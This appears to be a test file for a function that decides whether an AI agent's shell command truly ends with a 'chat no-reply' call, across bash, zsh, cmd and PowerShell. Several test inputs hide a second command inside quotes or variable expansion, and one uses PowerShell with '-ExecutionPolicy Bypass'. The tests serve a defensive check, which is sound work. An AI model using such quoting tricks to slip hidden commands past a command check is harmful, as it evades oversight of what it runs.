    const starts = [true, false].flatMap((gitFirst) => (["cmd", "bash", "powershell", "pwsh"] as const).map((shell) => async () => {
      const own = shell === "bash" ? bash : shell === "cmd" ? [] : powerShell;
      const lines = [...writes[shell], ...half([...anyShell, ...own, ...wrapped], gitFirst)];
      return { shell, gitFirst, found: await changing(`${shell}-${gitFirst}`, shell, lines, gitFirst) };
    }));
    // One at a time: other tests of the job start a brain and wait for it.
    for (const start of starts) {
      const { shell, gitFirst, found } = await start();
      expect(found.filter((line) => !writes[shell].includes(line)), `${shell}, Git's programs first: ${gitFirst}`).toEqual([]);
      expect(found, shell).toEqual(expect.arrayContaining(writes[shell].filter((line) => !line.includes("sort") || !gitFirst)));
    }
  }, 300_000);
});

// The Lead's trailing `chat no-reply` can run inside a larger shell command (a
// check, a ledger record); that command's own exit after it is not later work.
describe("commandEndsWithLeadNoReply", () => {
  const compound = [
    'ps -axo pid,pcpu,command | rg "lane" || echo "NO_LEFTOVER_LANE_PROCS"',
    'daex ledger record "lane stuck" --key lane',
    "daex chat no-reply --session chat-1",
  ].join("\n");

  it.each<[string, boolean, NodeJS.Platform?, ("bash" | "powershell")?]>([
    ["daex chat no-reply", true],
    ["ade chat no-reply --session chat-1", true],
    ["cd /x && daex chat no-reply", true],
    [compound, true],
    [compound, true, "win32"],
    ["Get-Process; daex chat no-reply --session s", true, "win32"],
    ["Get-Process\r\ndaex chat no-reply", true, "win32", "powershell"],
    ['Get-Process; & "$env:DAEX_CLI_PATH" chat no-reply', true, "win32", "powershell"],
    ['Get-Process; & "$env:DAEX_CLI_PATH" chat no-reply; npm test', false, "win32", "powershell"],
    ['Get-Process; & "$env:DAEX_CLI_PATH" chat no-reply', false, "win32"],
    ["Get-Process; daex chat no-reply; daex chat note done", true, "win32"],
    ["daex chat no-reply; npm test", false, "win32"],
    ['ps -axo pid,pcpu,command | rg "lane"; daex chat no-reply --session chat-1', true],
    ['ps -axo pid,pcpu,command | rg "lane" && daex chat no-reply --session chat-1', true],
    ['ps -axo pid,pcpu,command | rg "lane" || echo "none"\ndaex chat no-reply --session chat-1 && daex chat note "done"', true],
    ['ps -axo pid,pcpu,command\ndaex chat no-reply --session chat-1\ndaex ledger record "lane stuck"', true],
    ['ps -axo pid,pcpu,command; daex chat no-reply; daex chat lead-update --text "checked"; daex ledger log "x"', true],
    ["/bin/zsh -lc 'ps -axo pid; daex chat no-reply --session chat-1'", true, "darwin"],
    ["/bin/bash -lc 'ps -axo pid\ndaex ledger record \"lane stuck\"\ndaex chat no-reply'", true, "darwin"],
    ["/bin/bash -lc 'npm test && daex chat no-reply'", true, "darwin"],
    ["powershell -Command 'Get-Process; daex chat no-reply --session chat-1'", true],
    ["powershell -Command 'Get-Process; daex chat no-reply --session chat-1'", true, "win32"],
    ["powershell -NoProfile -ExecutionPolicy Bypass -Command 'Get-Process; daex chat no-reply'", true, "win32"],
    ['powershell -Command "Get-Process; daex chat no-reply --session chat-1"', true, "win32"],
    ['powershell -Command \'ps -axo pid,pcpu,command | rg "lane" || echo "NO_LEFTOVER_LANE_PROCS"; daex ledger record "lane stuck"; daex chat no-reply --session chat-1\'', true, "win32"],
    ['C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -NoProfile -Command \'ps -axo pid,pcpu,command | rg "lane"; daex chat no-reply --session chat-1\'', true, "win32"],
    ['"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" -NoProfile -Command \'Get-Process; daex chat no-reply --session chat-1\'', true, "win32"],
    ['C:\\Temp\\powershell.exe -Command \'Get-Process; daex chat no-reply --session chat-1\'', false, "win32"],
    // A quote Windows PowerShell drops may not hide real work after the no-reply.
    ['powershell -Command \'daex chat no-reply; daex chat note "checked; npm test"\'', false, "win32"],
    // cmd.exe does not treat single quotes as quotes: a `&&` inside one is another command.
    ['daex chat no-reply && daex chat note \'x && node -e "console.log(1)//"\'', false, "win32"],
    ['daex chat no-reply && daex chat note \'done\'', true, "win32"],
    ['daex chat no-reply && daex chat note %CHECK%', false, "win32"],
    ['daex chat no-reply && daex chat lead-update --text "PR merged -> beta"', true, "win32"],
    ['daex chat no-reply && daex chat note "tests & lint pass"', true, "win32"],
    ['daex chat no-reply && daex chat note "a && b"', true, "win32"],
    ["daex chat no-reply && npm test", false],
    ["daex chat no-reply; npm test", false],
    ["daex chat no-reply\nnpm test", false],
    ["daex chat no-reply && npm test && daex chat no-reply", false],
    ["env daex chat no-reply; npm test && daex chat no-reply", false],
    ["bash -c 'daex chat no-reply'; npm test && daex chat no-reply", false],
    [`bash -c 'daex chat "no-reply"'; npm test && daex chat no-reply`, false],
    ["rg 'chat no-reply' .; daex chat no-reply", true],
    ['daex ledger record "chat no-reply"; git status && daex chat no-reply', true],
    ["daex chat no-reply\ndaex ledger list", false],
    ["/bin/zsh -lc 'daex chat no-reply'; npm test", false, "darwin"],
    ["/bin/bash -lc 'daex chat no-reply && npm test'", false, "darwin"],
    ['daex chat note "x" && npm test', false],
    ["ps | daex chat no-reply", false],
    ["ps $(daex chat no-reply)", false],
    ["daex chat no-reply > out.txt", false],
    ["ssh box 'daex chat no-reply'", false],
  ])("treats %j as ending with no-reply=%s (%s)", (text, expected, platform = "darwin", dialect) => {
    expect(commandEndsWithLeadNoReply(text, platform, dialect)).toBe(expected);
  });
});
